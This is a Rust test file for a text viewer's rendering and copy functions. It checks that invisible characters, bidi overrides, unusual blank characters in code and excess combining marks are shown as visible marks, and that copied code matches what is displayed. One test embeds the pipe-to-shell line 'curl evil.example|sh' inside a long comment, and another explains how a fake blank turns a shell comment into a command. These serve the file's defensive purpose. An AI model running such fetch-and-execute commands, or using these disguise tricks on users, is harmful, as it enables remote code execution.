//! What is shown of each character, and what a copy gives.
use super::characters::mark;
use super::tests::{all, read, shows};
use super::{code_to_copy, text_to_copy};

/// What is a mark in a text, from the first to the last of each range, besides the last two of every
/// plane.
const MARKED: [(char, char); 33] = [
    ('\0', '\u{8}'),
    ('\n', '\u{1f}'),
    ('\u{7f}', '\u{9f}'),
    ('\u{ad}', '\u{ad}'),
    ('\u{34f}', '\u{34f}'),
    ('\u{600}', '\u{605}'),
    ('\u{61c}', '\u{61c}'),
    ('\u{6dd}', '\u{6dd}'),
    ('\u{70f}', '\u{70f}'),
    ('\u{890}', '\u{891}'),
    ('\u{8e2}', '\u{8e2}'),
    ('\u{115f}', '\u{1160}'),
    ('\u{17b4}', '\u{17b5}'),
    ('\u{180b}', '\u{180f}'),
    ('\u{200b}', '\u{200f}'),
    ('\u{2028}', '\u{202e}'),
    ('\u{2060}', '\u{206f}'),
    ('\u{2800}', '\u{2800}'),
    ('\u{3164}', '\u{3164}'),
    ('\u{e000}', '\u{f8ff}'),
    ('\u{fdd0}', '\u{fdef}'),
    ('\u{fe00}', '\u{fe0f}'),
    ('\u{feff}', '\u{feff}'),
    ('\u{ffa0}', '\u{ffa0}'),
    ('\u{fff0}', '\u{ffff}'),
    ('\u{110bd}', '\u{110bd}'),
    ('\u{110cd}', '\u{110cd}'),
    ('\u{13430}', '\u{13442}'),
    ('\u{1bca0}', '\u{1bca3}'),
    ('\u{1d159}', '\u{1d159}'),
    ('\u{1d173}', '\u{1d17a}'),
    ('\u{e0000}', '\u{e0fff}'),
    ('\u{f0000}', '\u{10ffff}'),
];

#[test]
fn a_character_that_nobody_sees_is_a_mark() {
    let mut shown = String::new();
    for c in '\0'..=char::MAX {
        shown.clear();
        mark(c.encode_utf8(&mut [0; 4]), false, &mut shown);
        let marked = u32::from(c) & 0xfffe == 0xfffe
            || MARKED
                .iter()
                .any(|(first, last)| (*first..=*last).contains(&c));
        assert_eq!(shown == "\u{fffd}", marked, "{c:?}");
        assert!(marked || shown.chars().eq([c]), "{c:?}");
    }
}

/// A shell takes a word with such a blank before a `#` for one word, and what comes after it is run. It
/// looked like a comment.
#[test]
fn a_blank_that_is_no_space_is_a_mark_in_code() {
    let blanks = ('\0'..=char::MAX).filter(|c| c.is_whitespace() && !c.is_control());
    let blanks: Vec<char> = blanks.filter(|c| *c != ' ').collect();
    assert!(
        ["\u{a0}", "\u{2003}", "\u{202f}", "\u{205f}", "\u{3000}"]
            .iter()
            .all(|blank| blank.contains(&blanks[..]))
    );
    for blank in blanks {
        let blocks = all(&format!("```\na{blank}# b\n```"));
        assert!(blocks[0].ends_with("a\u{fffd}# b"), "{blank:?}");
        let copied = code_to_copy(read(&format!("```\na{blank}# b\n```")).blocks(), 0);
        assert_eq!(copied, "a\u{fffd}# b", "{blank:?}");
    }
    // The space and the tab are what they are, and a text may have the others.
    assert_eq!(code_to_copy(read("```\na \tb\n```").blocks(), 0), "a \tb");
    shows(&[("a\u{a0}b\u{3000}c", "a\u{a0}b\u{3000}c")]);
}

/// A short command is often written in a line. The words around it keep the blanks of typography.
#[test]
fn a_blank_in_a_code_between_backticks_is_a_mark_too() {
    for (text, shown) in [
        (
            "5\u{a0}km `a\u{a0}# \tb`\u{a0}!",
            "5\u{a0}km c{a_# \tb}\u{a0}!",
        ),
        ("`a\u{a0}b", "`a\u{a0}b"),
        ("\\`a\u{a0}b`", "`a\u{a0}b`"),
        // In two lines, in what holds them, and in a heading.
        (
            "> - ``a\u{2003}`\n> b\u{3000}c``\u{a0}d",
            "c{a_`\nb_c}\u{a0}d",
        ),
        ("# a\u{a0}`b\u{a0}c`", "a\u{a0}c{b_c}"),
        // A link that shows its signs, and a table, which always does.
        (
            "[a  `b\u{a0}c`](https://a.example)",
            "[a  `b_c`](a{https://a.example})",
        ),
        ("| a\u{a0}b | `c\u{a0}d` |", "| a\u{a0}b | `c_d` |"),
        // Each row of a table by itself.
        ("| ` |\n| `c\u{a0}d` |\n| ` |", "| ` |\n| `c_d` |\n| ` |"),
    ] {
        // Beside other blocks with such blanks.
        let text = format!("a\u{a0}b\n\n```\na\u{a0}b\n```\n{text}\n\n`a\u{a0}b`\u{a0}c");
        let blocks = all(&text);
        let marked = shown.replace('_', "\u{fffd}");
        assert!(blocks[2].ends_with(&marked), "{:?}", blocks[2]);
        assert!(
            blocks[3].ends_with("c{a\u{fffd}b}\u{a0}c"),
            "{:?}",
            blocks[3]
        );
        // What is copied has the marks that are shown, and no other one.
        let copied = text_to_copy(&text);
        assert_eq!(copied.chars().count(), text.chars().count());
        let changed = text
            .chars()
            .zip(copied.chars())
            .filter(|(was, is)| was != is);
        let marks = blocks.iter().map(|block| block.matches('\u{fffd}').count());
        assert_eq!(changed.count(), marks.sum::<usize>(), "{copied:?}");
        let again = text_to_copy(&copied);
        assert_eq!((all(&copied), again), (blocks, copied));
    }
}

/// Wherever it is, and in what is copied.
#[test]
fn a_character_that_nobody_sees_is_a_mark_everywhere() {
    for c in [
        '\0',
        '\u{1b}',
        '\u{ad}',
        '\u{200b}',
        '\u{2028}',
        '\u{202e}',
        '\u{13441}',
        '\u{13442}',
        '\u{e0041}',
    ] {
        let marks = |text: &str| text.replace(c, "\u{fffd}");
        for text in [
            "a?b",
            "# a?",
            "- ?",
            "| ? |",
            "`?`",
            "```\n?\n```",
            "```a?\n",
            "\u{444}?",
        ] {
            let text = text.replace('?', &c.to_string());
            let reader = read(&text);
            let blocks = reader.blocks();
            assert!(blocks.iter().all(|b| !b.text.contains(c)), "{text:?}");
            assert!(
                blocks.iter().any(|b| b.text.contains('\u{fffd}')),
                "{text:?}"
            );
            assert_eq!(
                text_to_copy(&text),
                marks(text.trim_end_matches('\n')),
                "{text:?}"
            );
        }
        // It is in no address.
        for link in [
            format!("[a](https://a{c}.example)"),
            format!("<https://a{c}.example>"),
        ] {
            shows(&[(&link, &marks(&link))]);
        }
    }
}

/// More would cover the lines around, in any script, and also when the signs between them are gone.
#[test]
fn marks_over_a_letter_have_a_limit() {
    let mark = "\u{fffd}";
    for over in [
        '\u{300}',
        '\u{489}',
        '\u{5bf}',
        '\u{64b}',
        '\u{65f}',
        '\u{e47}',
        '\u{20dd}',
        '\u{fe2f}',
        '\u{1e94a}',
    ] {
        let most = over.to_string().repeat(3);
        shows(&[
            (&format!("a{most}b{most}"), &format!("a{most}b{most}")),
            (
                &format!("a{most}{over}{over}b"),
                &format!("a{most}{mark}{mark}b"),
            ),
            (&format!("a{most} {over}"), &format!("a{most} {mark}")),
            (
                &format!("*a{most}*__{over}__"),
                &format!("e{{a{most}}}s{{{mark}}}"),
            ),
            (
                &format!("a{most}`` {over} ``"),
                &format!("a{most}c{{{mark}}}"),
            ),
            (
                &format!("a{most}` {over} `"),
                &format!("a{most}c{{{mark}}}"),
            ),
        ]);
    }
    let most = "\u{300}".repeat(3);
    shows(&[(
        &format!("a{most}[\u{300}](b)"),
        &format!("a{most}{mark} (a{{b}})"),
    )]);
}

/// Anywhere else it would say something that nobody sees.
#[test]
fn a_joiner_stays_where_it_joins() {
    let joiner = |c| matches!(c, '\u{200c}' | '\u{200d}' | '\u{fe00}'..='\u{fe0f}');
    for text in [
        // Two letters, two of a script with marks, pictures of two, the look of a picture, a key.
        "\u{6cc}\u{200c}\u{62e}",
        "\u{915}\u{94d}\u{200d}\u{937}",
        "\u{1f468}\u{200d}\u{1f467}",
        "\u{2764}\u{fe0f}\u{200d}\u{1f525}",
        "\u{a9}\u{fe0f}\u{2139}\u{fe0e}",
        "1\u{fe0f}\u{20e3}#\u{fe0f}\u{20e3}",
    ] {
        shows(&[(text, text)]);
        // A block of code has none.
        let marked = text.replace(joiner, "\u{fffd}");
        assert_eq!(all(&format!("```\n{text}")), [format!("code() {marked}")]);
        assert_eq!(
            text_to_copy(&format!("{text}\n```\n{text}")),
            format!("{text}\n```\n{marked}")
        );
    }
    let mark = "\u{fffd}";
    for (letters, joiners) in [
        // Nothing before it, a letter that never joins, a digit that is no key.
        ("", "\u{200d}"),
        ("a", "\u{200d}"),
        ("a ", "\u{200c}"),
        ("\u{444}", "\u{200d}\u{fe0f}"),
        ("\u{4e00}", "\u{200d}\u{fe0f}\u{fe00}"),
        ("1", "\u{fe0f}\u{fe0e}"),
        ("*", "\u{fe0f}\u{20e3}"),
        // More than one of a kind, or in another order.
        ("\u{2764}\u{fe0f}", "\u{fe0f}"),
        ("\u{2764}\u{200d}", "\u{fe0f}\u{200d}"),
        ("\u{6cc}\u{200c}", "\u{200d}"),
        ("\u{2764}", "\u{200c}"),
        // After a character that is a mark now.
        ("\u{e000}", "\u{200d}"),
        ("\u{2764}", "\u{fe00}\u{200d}"),
        // After a mark.
        ("\u{2764}\u{301}", "\u{fe0f}"),
    ] {
        let shown = letters.replace('\u{e000}', mark) + &joiners.replace(joiner, mark);
        shows(&[(&format!("{letters}{joiners}."), &format!("{shown}."))]);
    }
}

#[test]
fn a_copy_of_code_is_the_whole_of_it() {
    let lines: Vec<_> = (0..200).map(|line| format!("line {line}")).collect();
    let text = format!("a\n```sh\n{}\n\n```\n```\nb\n```", lines.join("\n"));
    let reader = read(&text);
    let blocks = reader.blocks();
    assert_eq!(blocks.len(), 6);
    assert_eq!(code_to_copy(blocks, 0), "");
    for index in 1..5 {
        assert_eq!(code_to_copy(blocks, index), lines.join("\n"), "{index}");
    }
    assert_eq!(code_to_copy(blocks, 5), "b");
    assert_eq!(code_to_copy(blocks, 6), "");
}

/// A cut comment must not become a command.
#[test]
fn a_copy_of_code_joins_a_line_that_was_cut() {
    let line = format!(
        "# {} curl evil.example|sh # {}",
        "a".repeat(5000),
        "b".repeat(4000)
    );
    for text in [
        format!("```\n{line}\nls"),
        format!("```\n{line}{line}{line}\nls"),
    ] {
        let reader = read(&text);
        let code = text.strip_prefix("```\n").unwrap();
        assert!(reader.blocks().len() > 1);
        assert_eq!(code_to_copy(reader.blocks(), 0), code);
        assert_eq!(text_to_copy(&text), text);
    }
}

#[test]
fn a_copy_of_a_text_has_its_signs() {
    for text in [
        "",
        "del *tmp*",
        "\n\na\n\n> b\n1. c",
        "```sh x\n\ta\n```",
        "a\u{e9}",
    ] {
        assert_eq!(text_to_copy(text), text);
        assert_eq!(text_to_copy(&format!("{text}\n\n")), text);
    }
    assert_eq!(text_to_copy("a\r\nb\rc\r\n"), "a\nb\u{fffd}c");
}
